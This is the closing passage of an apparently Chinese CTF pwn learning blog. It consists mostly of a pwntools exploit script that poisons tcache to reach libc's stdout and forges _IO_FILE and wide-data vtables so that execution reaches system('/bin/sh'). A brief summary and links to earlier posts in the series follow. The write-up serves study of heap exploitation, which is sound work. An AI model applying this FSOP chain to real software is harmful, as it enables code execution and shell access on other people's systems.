+00e0 0x7f853d9dc760  87 28 ad fb 00 00 00 00  e3 c7 9d 3d 85 7f 00 00  │.(......│...=....│ <= stdout
+00f0 0x7f853d9dc770  e3 c7 9d 3d 85 7f 00 00  e3 c7 9d 3d 85 7f 00 00  │...=....│...=....│
'''

assert (libc_stdout - 0x10) & 0b1111 == 0
edit(7, p64(PROTECT_PTR(libc_stdout - 0x10)))   # e->key > stderr.vtable (or - 0x20 to _unused?)
AUTOGDB and g.execute('bins') and sleep(T)

add()   # 10
add()   # 11
AUTOGDB and g.execute('x/20gx $rebase(0x4060)') and sleep(T)
AUTOGDB and g.execute('p &_IO_2_1_stdout_') and sleep(T)

'''
_IO_file_xsputn > _IO_wfile_underflow_maybe_mmap
_IO_file_stat   > _IO_new_file_write
'''
libc_IO_wfile_jumps_maybe_mmap = libc.symbols['_IO_wfile_jumps_maybe_mmap']
libc_system = libc.symbols['system']

# copyed from @csome
# read(stdout->_fileno, stdout->_IO_buf_base, stdout->_IO_buf_end - stdout->_IO_buf_base)
payload1 = flat({
    0x00: 0x8000,                                   # _IO_USER_LOCK > disable lock
    0x38: libc_stdout,                              # _IO_buf_base  > read buf
    0x40: libc_stdout + 0x1c8,                      # _IO_buf_end   > read nbytes 0x1c8,
                                                    #                  size of _IO_FILE_plus + _IO_wide_data
    0x70: 0,                                        # _fileno       > read fd, stdin
    0xa0: libc_stdout + 0x100,                      # _wide_data    > writable address,
                                                    #                  or corrupt in fileops.c:717,
                                                    #                  decide_maybe_mmap: fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;
    0xc0: 0,                                        # _mode < 0
    0xd8: libc_IO_wfile_jumps_maybe_mmap - 0x18,    # vtable
}, filler=b"\x00")
payload1 = flat([0, libc_system], filler=b"\x00") + payload1  # stderr._unused2 and stderr.vtable

AUTOGDB and g.execute('b fileops.c:668') and sleep(T)
edit(11, payload1)
AUTOGDB and g.execute('p _IO_2_1_stdout_') and sleep(T)

payload2 = flat({
    0x00: u64(b'/bin/sh\x00'),
    0x08: libc_stdout,                          # _IO_read_ptr  > readable address,
                                                #                  or corrupu in fileops:537,
                                                #                  return *(unsigned char *) fp->_IO_read_ptr;
    0x38: libc_stdout,
    0x40: libc_stdout,                          # _IO_buf_end   > read n = 0,
    0xa0: libc_stdout + 0xe0,                   # _wide_data    > libc_stdout + 0xe0
    0xc0: 0,                                    # _mode < 0
    0xe0: {
        0xe0: libc_stdout - 0x8 - 0x20          # _wide_vtable  > _IO_WUNDERFLOW -> system
    }
}, filler=b"\x00")
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x8dfa8)}') and sleep(T)   # system
r.send(payload2)

AUTOGDB and g.execute(f'b *{hex(libc_base + 0x936a5)}') and sleep(T)   # ret
AUTOGDB and g.execute(f'b *{hex(libc_base + 0x59192)}') and sleep(T)    # system

r.interactive()
r.close()
```

# 总结

![](./images/05.webp)

# 历史笔记

- [PWN学习笔记vol.0 —— 复健与HNCTF 2022 WEEK4的ez_uaf](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)
- [PWN学习笔记vol.1 —— Tcache、setcontext和CISCN 2021初赛的silverwolf](https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext/)
- [PWN学习笔记vol.2 —— Off by one、Unlink和巅峰极客 2022的smallcontainer](https://tover.xyz/p/PWN-Note-2-Off-by-One-and-Unlink/)
- [PWN学习笔记vol.3 —— Libc-2.34的Tcache机制和_IO_FILE](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File/)
